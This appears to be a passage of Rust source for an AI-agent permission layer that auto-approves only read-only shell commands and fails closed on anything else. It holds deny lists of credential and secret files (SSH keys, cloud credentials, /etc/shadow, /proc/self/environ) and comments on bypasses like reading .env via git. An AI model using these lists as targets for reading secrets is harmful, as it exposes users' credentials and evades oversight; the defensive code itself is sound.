//! Typed [`AgentPermissionPolicy`] and strict, fail-closed, pure-Rust shell-command classifier
//! used by [`crate::inbox_broker::InboxBroker`] to auto-allow provably read-only inspection
//! commands (or workspace-scoped non-destructive commands when configured) without prompting.

use impromptu_core::redact::REDACTED;
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::path::{Component, Path, PathBuf};

/// Store event emitted whenever a shell permission request is auto-approved by policy.
pub const EVENT_PERMISSION_AUTO_ALLOWED: &str = "agents.permission_auto_allowed";
/// `InteractionDecision::decided_by` marker for non-fatal permission timeout denials.
pub const DECIDED_BY_POLICY_TIMEOUT: &str = "policy:timeout";
/// Prefix shared by `InteractionDecision::decided_by` values for policy auto-approvals.
pub const DECIDED_BY_AUTO_ALLOW_PREFIX: &str = "policy:auto_allow_";

const MAX_COMMAND_BYTES: usize = 4096;
const MAX_CHAIN_SEGMENTS: usize = 8;
const MAX_ARGS_PER_SEGMENT: usize = 64;

const TRUSTED_BIN_PREFIXES: &[&str] = &[
    "/bin/",
    "/usr/bin/",
    "/usr/local/bin/",
    "/opt/homebrew/bin/",
];

const COMMAND_INPUT_KEYS: &[&str] = &[
    "command",
    "cmd",
    "CommandLine",
    "command_line",
    "commandLine",
    "shell_command",
];

const CWD_INPUT_KEYS: &[&str] = &[
    "cwd",
    "Cwd",
    "workdir",
    "working_directory",
    "workingDirectory",
    "dir",
    "directory",
    "dir_path",
];

const BACKGROUND_INPUT_KEYS: &[&str] = &["background", "is_background", "run_in_background"];

const BENIGN_SHELL_META_KEYS: &[&str] = &[
    "timeout",
    "timeout_ms",
    "timeout_seconds",
    "timeoutMs",
    "description",
    "reason",
    "SafeToAutoRun",
    "WaitMsBeforeAsync",
    "Blocking",
    "OutputPriority",
    "item_id",
    "verbose",
    "explanation",
    "justification",
];

const SENSITIVE_PATH_COMPONENTS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".gpg",
    ".netrc",
    ".git-credentials",
    ".npmrc",
    ".pypirc",
    ".env",
    ".docker",
    "id_rsa",
    "id_dsa",
    "id_ecdsa",
    "id_ed25519",
    "application_default_credentials.json",
    "credentials.db",
    "access_tokens.db",
    "legacy_credentials",
];

const SENSITIVE_PATH_SUFFIXES: &[&str] = &[".pem", ".key", ".p12", ".pfx", ".kdbx", ".keystore"];

const SENSITIVE_SUBPATHS: &[&str] = &[
    ".aws/credentials",
    ".aws/config",
    ".kube/config",
    ".config/gcloud/credentials",
    ".config/gcloud/access_tokens",
    ".config/gh/hosts.yml",
    "etc/shadow",
    "etc/gshadow",
    "etc/master.passwd",
    "etc/sudoers",
];

/// Configurable shell-command permission policy for peer agent sessions
/// (`[plugins.agents].permission_policy`).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum AgentPermissionPolicy {
    /// Auto-approve provably read-only inspection commands; prompt for everything else.
    #[default]
    AutoAllowReadOnly,
    /// Prompt via Inbox for every shell command.
    AlwaysAsk,
    /// Auto-approve provably read-only commands plus strictly allowlisted, non-destructive
    /// commands whose working directory and path arguments stay inside the session workspace.
    AutoAllowInWorkspace,
}

impl AgentPermissionPolicy {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::AutoAllowReadOnly => "auto_allow_read_only",
            Self::AlwaysAsk => "always_ask",
            Self::AutoAllowInWorkspace => "auto_allow_in_workspace",
        }
    }

    pub const fn decided_by(self) -> &'static str {
        match self {
            Self::AutoAllowReadOnly => "policy:auto_allow_read_only",
            Self::AlwaysAsk => "policy:always_ask",
            Self::AutoAllowInWorkspace => "policy:auto_allow_in_workspace",
        }
    }
}

/// Unambiguous shell command invocation extracted from a permission `input_preview`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellInvocation {
    pub command: String,
    pub cwd: Option<String>,
}

/// Classification of whether a permission request represents a shell invocation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ShellPermissionMatch {
    /// Not a shell execution tool; use standard `DoorClass` policy evaluation.
    NotShell,
    /// A shell execution tool whose payload is missing, ambiguous, redacted, MCP-scoped,
    /// backgrounded, or carries unrecognized/override fields (must fail closed to Inbox).
    ShellUnparseable,
    /// A clean, unambiguous shell invocation eligible for [`AgentPermissionPolicy`] checks.
    Shell(ShellInvocation),
}

/// Returns `true` when `tool_name` is a recognized shell-execution tool identifier or title.
pub fn is_known_shell_tool_name(tool_name: &str) -> bool {
    let lower = tool_name.trim().to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "bash"
            | "sh"
            | "zsh"
            | "shell"
            | "run_shell"
            | "run_command"
            | "run_shell_command"
            | "execute_command"
            | "execute"
            | "exec_command"
            | "command_execution"
            | "shell_command"
            | "terminal"
            | "run command"
            | "run shell command"
            | "execute command"
    )
}

/// Classifies a permission request's `(tool_name, scope, input_preview)` as a shell invocation.
///
/// Fails closed: MCP-scoped permissions are never auto-allowed as shell commands, and any
/// unknown `input_preview` key (such as `env`, `stdin`, `script`, `shell`, `url`, or `path`),
/// conflicting command/cwd keys, background execution flag, or redaction placeholder produces
/// [`ShellPermissionMatch::ShellUnparseable`] for known shell tools (or `NotShell` otherwise).
pub fn classify_shell_permission(
    tool_name: &str,
    scope: Option<&str>,
    input_preview: &Value,
) -> ShellPermissionMatch {
    let known = is_known_shell_tool_name(tool_name);
    let is_mcp_scope = scope.is_some_and(|s| s.trim().starts_with("mcp:"));
    if is_mcp_scope {
        return if known {
            ShellPermissionMatch::ShellUnparseable
        } else {
            ShellPermissionMatch::NotShell
        };
    }
    if known {
        return match extract_shell_invocation(input_preview) {
            Some(inv) => ShellPermissionMatch::Shell(inv),
            None => ShellPermissionMatch::ShellUnparseable,
        };
    }
    // ACP servers occasionally omit `tool_call.name` and set `title` to the command itself
    // (or `"Run <cmd>"`), or fall back to `"acp_tool"`. Only match when `input_preview`
    // strictly contains recognized shell-invocation keys and an unambiguous command string.
    let trimmed = tool_name.trim();
    if let Some(inv) = extract_shell_invocation(input_preview) {
        let cmd_trimmed = inv.command.trim();
        let title_matches = trimmed.eq_ignore_ascii_case("acp_tool")
            || trimmed == cmd_trimmed
            || trimmed
                .strip_prefix("Run ")
                .is_some_and(|rest| rest.trim() == cmd_trimmed);
        if title_matches {
            return ShellPermissionMatch::Shell(inv);
        }
    }
    ShellPermissionMatch::NotShell
}

fn contains_redaction(s: &str) -> bool {
    s.contains(REDACTED) || s.contains("[REDACTED")
}

fn extract_shell_invocation(input_preview: &Value) -> Option<ShellInvocation> {
    let map = input_preview.as_object()?;
    let mut command: Option<String> = None;
    let mut cwd: Option<String> = None;
    for (k, v) in map {
        let key = k.as_str();
        if COMMAND_INPUT_KEYS.contains(&key) {
            if v.is_null() {
                continue;
            }
            let s = v.as_str()?;
            if s.trim().is_empty() || contains_redaction(s) {
                return None;
            }
            if let Some(prev) = &command {
                if prev != s {
                    return None;
                }
            } else {
                command = Some(s.to_string());
            }
        } else if CWD_INPUT_KEYS.contains(&key) {
            if v.is_null() {
                continue;
            }
            let s = v.as_str()?.trim();
            if s.is_empty() {
                continue;
            }
            if contains_redaction(s) {
                return None;
            }
            if let Some(prev) = &cwd {
                if prev != s {
                    return None;
                }
            } else {
                cwd = Some(s.to_string());
            }
        } else if BACKGROUND_INPUT_KEYS.contains(&key) {
            if !v.is_null() && v.as_bool() != Some(false) {
                return None;
            }
        } else if key == "Blocking" {
            if !v.is_null() && v.as_bool() != Some(true) {
                return None;
            }
        } else if BENIGN_SHELL_META_KEYS.contains(&key) {
            continue;
        } else {
            return None;
        }
    }
    Some(ShellInvocation {
        command: command?,
        cwd,
    })
}

/// Returns `true` only when `cmd` is a single simple command (or a bounded `&&` chain of simple
/// commands) with zero redirections, pipes, substitutions, subshells, backgrounding, unquoted
/// globs, control characters, or environment overrides, and every segment matches the strict
/// read-only inspection allowlist without write, exec, hang, or secret-dumping flags/paths.
pub fn is_provably_read_only_shell_command(cmd: &str) -> bool {
    let Some(segments) = parse_and_chain(cmd) else {
        return false;
    };
    segments.iter().all(|argv| is_read_only_argv(argv))
}

/// Returns `true` when `cmd` is either provably read-only or a strictly allowlisted,
/// non-destructive command (or `&&` chain thereof) whose working directory and every path
/// argument remain lexically inside the absolute `workspace_root`.
pub fn is_workspace_scoped_non_destructive_shell_command(
    cmd: &str,
    cwd: Option<&Path>,
    workspace_root: &Path,
) -> bool {
    if is_provably_read_only_shell_command(cmd) {
        return true;
    }
    let Some(ws) = normalize_abs_path(workspace_root) else {
        return false;
    };
    if ws.parent().is_none() {
        // Never treat filesystem root `/` as a scoped workspace.
        return false;
    }
    let base_cwd = match cwd {
        Some(c) => {
            let Some(resolved) = resolve_within_workspace(c, &ws, &ws) else {
                return false;
            };
            resolved
        }
        None => ws.clone(),
    };
    let Some(segments) = parse_and_chain(cmd) else {
        return false;
    };
    segments.iter().all(|argv| {
        is_read_only_argv(argv) || is_workspace_non_destructive_argv(argv, &base_cwd, &ws)
    })
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum LexState {
    Unquoted,
    SingleQuoted,
    DoubleQuoted,
}

fn parse_and_chain(cmd: &str) -> Option<Vec<Vec<String>>> {
    if cmd.is_empty() || cmd.len() > MAX_COMMAND_BYTES || contains_redaction(cmd) {
        return None;
    }
    if cmd.chars().any(|c| c.is_control() && c != '\t') {
        return None;
    }
    // Reject command/parameter substitution sequences globally, even inside quotes, so a
    // downstream non-POSIX wrapper can never re-evaluate them.
    if cmd.contains('`') || cmd.contains("$(") || cmd.contains("${") {
        return None;
    }

    let mut segments: Vec<Vec<String>> = Vec::new();
    let mut argv: Vec<String> = Vec::new();
    let mut word = String::new();
    let mut in_word = false;
    let mut state = LexState::Unquoted;
    let mut chars = cmd.chars().peekable();

    let push_word = |argv: &mut Vec<String>, word: &mut String, in_word: &mut bool| -> bool {
        if *in_word {
            if argv.len() >= MAX_ARGS_PER_SEGMENT {
                return false;
            }
            argv.push(std::mem::take(word));
            *in_word = false;
        }
        true
    };

    while let Some(c) = chars.next() {
        match state {
            LexState::Unquoted => match c {
                ' ' | '\t' => {
                    if !push_word(&mut argv, &mut word, &mut in_word) {
                        return None;
                    }
                }
                '&' => {
                    if chars.next() != Some('&') || chars.peek() == Some(&'&') {
                        return None;
                    }
                    if !push_word(&mut argv, &mut word, &mut in_word) {
                        return None;
                    }
                    if argv.is_empty() || segments.len() + 1 >= MAX_CHAIN_SEGMENTS {
                        return None;
                    }
                    segments.push(std::mem::take(&mut argv));
                }
                ';' | '|' | '>' | '<' | '`' | '$' | '(' | ')' | '{' | '}' | '#' | '!' | '*'
                | '?' | '[' | ']' => return None,
                '\'' => {
                    in_word = true;
                    state = LexState::SingleQuoted;
                }
                '"' => {
                    in_word = true;
                    state = LexState::DoubleQuoted;
                }
                '\\' => {
                    let next = chars.next()?;
                    if !matches!(
                        next,
                        ' ' | '\t'
                            | '\''
                            | '"'
                            | '\\'
                            | '-'
                            | '.'
                            | '/'
                            | '_'
                            | ':'
                            | '='
                            | '+'
                            | ','
                            | '@'
                    ) {
                        return None;
                    }
                    in_word = true;
                    word.push(next);
                }
                _ => {
                    in_word = true;
                    word.push(c);
                }
            },
            LexState::SingleQuoted => {
                if c == '\'' {
                    state = LexState::Unquoted;
                } else {
                    word.push(c);
                }
            }
            LexState::DoubleQuoted => match c {
                '"' => state = LexState::Unquoted,
                '$' | '`' | '!' => return None,
                '\\' => {
                    let next = chars.next()?;
                    if !matches!(next, '"' | '\\') {
                        return None;
                    }
                    word.push(next);
                }
                _ => word.push(c),
            },
        }
    }

    if state != LexState::Unquoted {
        return None;
    }
    if !push_word(&mut argv, &mut word, &mut in_word) || argv.is_empty() {
        return None;
    }
    segments.push(argv);
    Some(segments)
}

fn resolve_executable_name(arg0: &str) -> Option<&str> {
    if arg0.is_empty() || arg0.starts_with('-') || arg0.contains('=') {
        return None;
    }
    if !arg0.contains('/') {
        return Some(arg0);
    }
    for prefix in TRUSTED_BIN_PREFIXES {
        if let Some(rest) = arg0.strip_prefix(prefix) {
            if !rest.is_empty()
                && !rest.contains('/')
                && !rest.starts_with('-')
                && rest != "."
                && rest != ".."
            {
                return Some(rest);
            }
        }
    }
    None
}

const SENSITIVE_GLOB_PROBES: &[&str] = &[
    ".env",
    ".env.local",
    ".ssh",
    ".gnupg",
    ".gpg",
    ".netrc",
    ".git-credentials",
    ".npmrc",
    ".pypirc",
    ".docker",
    "id_rsa",
    "id_dsa",
    "id_ecdsa",
    "id_ed25519",
    "credentials.db",
    "access_tokens.db",
    "legacy_credentials",
    "a.pem",
    "a.key",
    "a.p12",
    "a.pfx",
    "a.kdbx",
    "a.keystore",
    "shadow",
    "gshadow",
    "environ",
];

const BLOCKING_OR_INFINITE_DEVICES: &[&str] = &[
    "dev/stdin",
    "dev/fd/0",
    "dev/zero",
    "dev/urandom",
    "dev/random",
    "dev/full",
    "dev/tty",
];

const MAX_GLOB_BRACE_EXPANSIONS: usize = 16;

fn collapse_path_components(lower_slash: &str) -> Vec<&str> {
    let is_abs = lower_slash.starts_with('/');
    let mut collapsed: Vec<&str> = Vec::new();
    for comp in lower_slash.split('/') {
        if comp.is_empty() || comp == "." {
            continue;
        }
        if comp == ".." {
            if matches!(collapsed.last().copied(), Some(prev) if prev != "..") {
                collapsed.pop();
            } else if !is_abs {
                collapsed.push("..");
            }
            continue;
        }
        collapsed.push(comp);
    }
    collapsed
}

fn is_sensitive_component(comp: &str) -> bool {
    SENSITIVE_PATH_COMPONENTS.contains(&comp)
        || comp.starts_with(".env.")
        || SENSITIVE_PATH_SUFFIXES.iter().any(|s| comp.ends_with(s))
}

fn is_sensitive_path(raw: &str) -> bool {
    let lower = raw.trim().to_ascii_lowercase().replace('\\', "/");
    if lower.is_empty() {
        return false;
    }
    // Check raw components first so traversing through a sensitive directory (e.g. `.ssh/../x`)
    // also fails closed, then collapse `..` so `foo/..` cannot evade subpath or `proc` checks.
    for comp in lower.split('/').filter(|c| !c.is_empty() && *c != "." && *c != "..") {
        if is_sensitive_component(comp) {
            return true;
        }
    }
    let collapsed = collapse_path_components(&lower);
    let joined = collapsed.join("/");
    if SENSITIVE_SUBPATHS.iter().any(|sub| {
        joined == *sub
            || joined.starts_with(&format!("{sub}/"))
            || joined.contains(&format!("/{sub}"))
    }) {
        return true;
    }
    if let Some(proc_idx) = collapsed.iter().position(|c| *c == "proc") {
        if collapsed[proc_idx + 1..]
            .iter()
            .any(|c| matches!(*c, "environ" | "mem" | "kcore"))
        {
            return true;
        }
    }
    false
}

fn is_blocking_or_infinite_device(raw: &str) -> bool {
    let lower = raw.trim().to_ascii_lowercase().replace('\\', "/");
    if lower.is_empty() {
        return false;
    }
    let collapsed = collapse_path_components(&lower);
    let without_leading_up = collapsed
        .iter()
        .copied()
        .skip_while(|c| *c == "..")
        .collect::<Vec<_>>();
    let joined = without_leading_up.join("/");
    if BLOCKING_OR_INFINITE_DEVICES.contains(&joined.as_str()) {
        return true;
    }
    if let Some(proc_idx) = without_leading_up.iter().position(|c| *c == "proc") {
        if without_leading_up[proc_idx + 1..].ends_with(&["fd", "0"]) {
            return true;
        }
    }
    false
}

fn expand_glob_braces(pat: &str) -> Option<Vec<String>> {
    let mut out = vec![String::new()];
    let mut rest = pat;
    while let Some(open) = rest.find('{') {
        let prefix = &rest[..open];
        if prefix.contains('}') {
            return None;
        }
        let after_open = &rest[open + 1..];
        let close = after_open.find('}')?;
        let inner = &after_open[..close];
        if inner.contains('{') {
            return None;
        }
        let mut next = Vec::new();
        for base in &out {
            for alt in inner.split(',') {
                if next.len() >= MAX_GLOB_BRACE_EXPANSIONS {
                    return None;
                }
                let mut combined = String::with_capacity(base.len() + prefix.len() + alt.len());
                combined.push_str(base);
                combined.push_str(prefix);
                combined.push_str(alt);
                next.push(combined);
            }
        }
        out = next;
        rest = &after_open[close + 1..];
    }
    if rest.contains('}') {
        return None;
    }
    for base in &mut out {
        base.push_str(rest);
    }
    Some(out)
}

fn normalize_glob_classes(pat: &str) -> Option<String> {
    let mut out = String::with_capacity(pat.len());
    let mut chars = pat.chars();
    while let Some(ch) = chars.next() {
        if ch == '[' {
            let mut closed = false;
            for inner in chars.by_ref() {
                if inner == '[' || inner == '\\' {
                    return None;
                }
                if inner == ']' {
                    closed = true;
                    break;
                }
            }
            if !closed {
                return None;
            }
            out.push('?');
        } else if ch == ']' {
            return None;
        } else {
            out.push(ch);
        }
    }
    Some(out)
}

fn wildcard_matches(pat: &str, text: &str) -> bool {
    let p: Vec<char> = pat.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star_pi: Option<usize> = None;
    let mut star_ti = 0usize;
    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star_pi = Some(pi);
            star_ti = ti;
            pi += 1;
        } else if let Some(sp) = star_pi {
            pi = sp + 1;
            star_ti += 1;
            ti = star_ti;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

/// Checks whether a `rg -g/--glob/--iglob` or `grep --include` pattern is safe to auto-allow.
/// Positive ripgrep globs override hidden-file and ignore rules (so `-g '.env'`, `-g '.*'`, and
/// `-g '*'` all match `.env`), while negated globs (`!pat`) only exclude files.
fn is_safe_include_glob(raw: &str, allow_negation: bool) -> bool {
    if allow_negation && raw.starts_with('!') {
        return true;
    }
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.contains('\\') {
        return false;
    }
    let Some(alts) = expand_glob_braces(trimmed) else {
        return false;
    };
    for alt in alts {
        if is_sensitive_path(&alt) {
            return false;
        }
        let Some(simple) = normalize_glob_classes(&alt) else {
            return false;
        };
        let lower = simple.to_ascii_lowercase().replace('\\', "/");
        let collapsed = collapse_path_components(&lower);
        if let Some(last) = collapsed.last().copied() {
            if SENSITIVE_GLOB_PROBES.iter().any(|probe| wildcard_matches(last, probe)) {
                return false;
            }
        }
        if collapsed.len() >= 2 {
            for start in 0..collapsed.len() - 1 {
                if collapsed[start] == "**" {
                    continue;
                }
                let tail = collapsed[start..].join("/");
                if SENSITIVE_SUBPATHS.iter().any(|sub| wildcard_matches(&tail, sub))
                    || ["proc/self/environ", "proc/self/mem", "proc/kcore"]
                        .iter()
                        .any(|sub| wildcard_matches(&tail, sub))
                {
                    return false;
                }
            }
        }
    }
    true
}

fn is_safe_git_operand(op: &str) -> bool {
    if is_sensitive_path(op) {
        return false;
    }
    // Inspect `rev:path`, `:stage:path`, and `:(magic)path` suffixes so `git show HEAD:.env`
    // cannot bypass `is_sensitive_path`.
    let mut rest = op;
    while let Some((_, after)) = rest.split_once(':') {
        if is_sensitive_path(after) {
            return false;
        }
        if let Some(stripped) = after
            .strip_prefix('(')
            .and_then(|s| s.split_once(')').map(|(_, p)| p))
        {
            if is_sensitive_path(stripped) {
                return false;
            }
        }
        rest = after;
    }
    true
}

fn is_version_or_help(arg: &str) -> bool {
    matches!(arg, "--version" | "--help")
}

#[derive(Default)]
struct FlagSpec<'a> {
    short_bool: &'a str,
    /// Short flags that strictly require an argument (`-Xval` or `-X val`).
    short_val: &'a str,
    /// Short flags whose argument is optional/attached-only (`-X` or `-Xval`); never consume
    /// `args[i + 1]`.
    short_opt_val: &'a str,
    long_bool: &'a [&'a str],
    /// Long flags that strictly require an argument (`--flag=val` or `--flag val`).
    long_val: &'a [&'a str],
    /// Long flags that accept a value only via `--flag=val` (pair with `long_bool` when bare
    /// `--flag` is also valid); never consume `args[i + 1]`.
    long_eq_val: &'a [&'a str],
}

#[derive(Default)]
struct ParsedFlags<'a> {
    operands: Vec<&'a str>,
    seen_short: Vec<char>,
    seen_long: Vec<&'a str>,
    short_values: Vec<(char, &'a str)>,
    long_values: Vec<(&'a str, &'a str)>,
}

impl<'a> ParsedFlags<'a> {
    fn has_short(&self, ch: char) -> bool {
        self.seen_short.contains(&ch)
    }

    fn has_long(&self, name: &str) -> bool {
        self.seen_long.contains(&name)
    }

    fn has_version_or_help(&self) -> bool {
        self.has_long("--version") || self.has_long("--help")
    }

    fn values_for_short(&self, ch: char) -> impl Iterator<Item = &'a str> + '_ {
        self.short_values
            .iter()
            .filter(move |(k, _)| *k == ch)
            .map(|(_, v)| *v)
    }

    fn values_for_long<'b>(&'b self, name: &'b str) -> impl Iterator<Item = &'a str> + 'b {
        self.long_values
            .iter()
            .filter(move |(k, _)| *k == name)
            .map(|(_, v)| *v)
    }
}

/// Parses `args` against an explicit allowlist of flags and returns the parsed flags, values,
/// and positional operands, or `None` on any unknown flag or missing required flag argument.
fn parse_allowed_flags<'a>(args: &'a [String], spec: &FlagSpec<'_>) -> Option<ParsedFlags<'a>> {
    debug_assert!(
        spec.long_val.iter().all(|f| !spec.long_bool.contains(f)),
        "optional-arg long flags belong in long_eq_val, not long_val"
    );
    debug_assert!(
        spec.short_val
            .chars()
            .all(|c| !spec.short_bool.contains(c) && !spec.short_opt_val.contains(c)),
        "optional-arg short flags belong in short_opt_val, not short_val"
    );
    let mut parsed = ParsedFlags::default();
    let mut i = 0;
    let mut after_dd = false;
    while i < args.len() {
        let a = args[i].as_str();
        if after_dd {
            parsed.operands.push(a);
            i += 1;
            continue;
        }
        if a == "--" {
            after_dd = true;
            i += 1;
            continue;
        }
        if let Some(rest) = a.strip_prefix("--") {
            if let Some((name, val)) = rest.split_once('=') {
                let full = &a[..2 + name.len()];
                if !spec.long_val.contains(&full) && !spec.long_eq_val.contains(&full) {
                    return None;
                }
                parsed.seen_long.push(full);
                parsed.long_values.push((full, val));
            } else if spec.long_bool.contains(&a) {
                parsed.seen_long.push(a);
            } else if spec.long_val.contains(&a) {
                i += 1;
                let val = args.get(i)?.as_str();
                parsed.seen_long.push(a);
                parsed.long_values.push((a, val));
            } else {
                return None;
            }
            i += 1;
            continue;
        }
        if let Some(rest) = a.strip_prefix('-') {
            if rest.is_empty() {
                parsed.operands.push(a);
                i += 1;
                continue;
            }
            let mut chars = rest.chars();
            while let Some(ch) = chars.next() {
                if spec.short_opt_val.contains(ch) {
                    parsed.seen_short.push(ch);
                    let rem = chars.as_str();
                    if !rem.is_empty() {
                        parsed.short_values.push((ch, rem));
                    }
                    break;
                }
                if spec.short_val.contains(ch) {
                    parsed.seen_short.push(ch);
                    let rem = chars.as_str();
                    let val = if rem.is_empty() {
                        i += 1;
                        args.get(i)?.as_str()
                    } else {
                        rem
                    };
                    parsed.short_values.push((ch, val));
                    break;
                }
                if !spec.short_bool.contains(ch) {
                    return None;
                }
                parsed.seen_short.push(ch);
            }
            i += 1;
            continue;
        }
        parsed.operands.push(a);
        i += 1;
    }
    Some(parsed)
}

fn all_safe_paths(operands: &[&str]) -> bool {
    operands.iter().all(|p| !is_sensitive_path(p))
}

fn all_safe_readable_paths(operands: &[&str]) -> bool {
    operands
        .iter()
        .all(|p| *p != "-" && !is_sensitive_path(p) && !is_blocking_or_infinite_device(p))
}

fn all_safe_git_operands(operands: &[&str]) -> bool {
    operands.iter().all(|op| is_safe_git_operand(op))
}

fn is_read_only_argv(argv: &[String]) -> bool {
    let Some(exe) = argv.first().and_then(|a| resolve_executable_name(a)) else {
        return false;
    };
    let args = &argv[1..];
    match exe {
        "which" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "as",
                long_bool: &["--all", "--version", "--help"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| !p.operands.is_empty() || p.has_version_or_help()),
        "command" => {
            let Some(first) = args.first().map(String::as_str) else {
                return false;
            };
            matches!(first, "-v" | "-V")
                && args.len() >= 2
                && args[1..].iter().all(|a| !a.is_empty() && !a.starts_with('-'))
        }
        "type" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "atpPf",
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| !p.operands.is_empty()),
        "pwd" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "LP",
                long_bool: &["--logical", "--physical", "--version", "--help"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.is_empty()),
        "uname" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "asnrvmpio",
                long_bool: &[
                    "--all",
                    "--kernel-name",
                    "--nodename",
                    "--kernel-release",
                    "--kernel-version",
                    "--machine",
                    "--processor",
                    "--hardware-platform",
                    "--operating-system",
                    "--version",
                    "--help",
                ],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.is_empty()),
        "whoami" => args.is_empty() || (args.len() == 1 && is_version_or_help(&args[0])),
        "uptime" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "psVh",
                long_bool: &["--pretty", "--since", "--version", "--help"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.is_empty()),
        "id" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "ugGnrZ",
                long_bool: &[
                    "--user",
                    "--group",
                    "--groups",
                    "--name",
                    "--real",
                    "--context",
                    "--version",
                    "--help",
                ],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.len() <= 1 && p.operands.iter().all(|o| !o.starts_with('-'))),
        "hostname" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "fsdiIaAy",
                long_bool: &[
                    "--fqdn",
                    "--long",
                    "--short",
                    "--domain",
                    "--ip-address",
                    "--all-ip-addresses",
                    "--alias",
                    "--all-fqdns",
                    "--version",
                    "--help",
                ],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| p.operands.is_empty()),
        "date" => is_read_only_date(args),
        "ls" => parse_allowed_flags(
            args,
            &FlagSpec {
                // Omit `-w`/`-I`/`-T`: GNU takes an argument while BSD/macOS treats them as bools.
                short_bool: "1aAbBcCdDfFgGhHilLmMnNoOpqQrRsStuvVxXZ@",
                long_bool: &[
                    "--all",
                    "--almost-all",
                    "--directory",
                    "--human-readable",
                    "--inode",
                    "--numeric-uid-gid",
                    "--recursive",
                    "--reverse",
                    "--size",
                    "--classify",
                    "--full-time",
                    "--group-directories-first",
                    "--no-group",
                    "--color",
                    "--version",
                    "--help",
                ],
                long_val: &["--sort", "--time", "--time-style", "--format", "--block-size"],
                long_eq_val: &["--color"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| all_safe_paths(&p.operands)),
        "stat" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "Lft",
                short_val: "c",
                long_bool: &[
                    "--dereference",
                    "--file-system",
                    "--terse",
                    "--version",
                    "--help",
                ],
                long_val: &["--format", "--printf"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            (!p.operands.is_empty() || p.has_version_or_help())
                && p.operands.iter().all(|o| *o != "-")
                && all_safe_paths(&p.operands)
        }),
        "file" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "bhiILNpsv",
                long_bool: &[
                    "--brief",
                    "--mime",
                    "--mime-type",
                    "--mime-encoding",
                    "--dereference",
                    "--no-dereference",
                    "--version",
                    "--help",
                ],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            (!p.operands.is_empty() || p.has_version_or_help() || p.has_short('v'))
                && all_safe_readable_paths(&p.operands)
        }),
        "head" | "tail" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "qv",
                short_val: "nc",
                long_bool: &["--quiet", "--silent", "--verbose", "--version", "--help"],
                long_val: &["--lines", "--bytes"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            (!p.operands.is_empty() || p.has_version_or_help())
                && all_safe_readable_paths(&p.operands)
        }),
        "cat" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "AbEnstTuv",
                long_bool: &[
                    "--show-all",
                    "--number-nonblank",
                    "--show-ends",
                    "--number",
                    "--squeeze-blank",
                    "--show-tabs",
                    "--show-nonprinting",
                    "--version",
                    "--help",
                ],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            (!p.operands.is_empty() || p.has_version_or_help())
                && all_safe_readable_paths(&p.operands)
        }),
        "wc" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "cmlwL",
                long_bool: &[
                    "--bytes",
                    "--chars",
                    "--lines",
                    "--words",
                    "--max-line-length",
                    "--version",
                    "--help",
                ],
                long_eq_val: &["--total"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            (!p.operands.is_empty() || p.has_version_or_help())
                && all_safe_readable_paths(&p.operands)
        }),
        "readlink" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "femnqsv",
                long_bool: &[
                    "--canonicalize",
                    "--canonicalize-existing",
                    "--canonicalize-missing",
                    "--no-newline",
                    "--quiet",
                    "--silent",
                    "--verbose",
                    "--version",
                    "--help",
                ],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            (!p.operands.is_empty() || p.has_version_or_help()) && all_safe_paths(&p.operands)
        }),
        "realpath" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "eEmLPqs",
                long_bool: &[
                    "--canonicalize-existing",
                    "--canonicalize-missing",
                    "--logical",
                    "--physical",
                    "--quiet",
                    "--strip",
                    "--no-symlinks",
                    "--version",
                    "--help",
                ],
                long_val: &["--relative-to", "--relative-base"],
                ..FlagSpec::default()
            },
        )
        .is_some_and(|p| {
            (!p.operands.is_empty() || p.has_version_or_help()) && all_safe_paths(&p.operands)
        }),
        "df" => parse_allowed_flags(
            args,
            &FlagSpec {
                short_bool: "ahHiklmPT",
                short_val: "Btx",
                long_bool: &[
                    "--all",
                    "--human-readable",
                    "--si",
                    "--inodes",
                    "--local",
                    "--portability",
                    "--print-type",
                    "--total",
                    "--output",
                    "--version",
                    "--help",
                ],
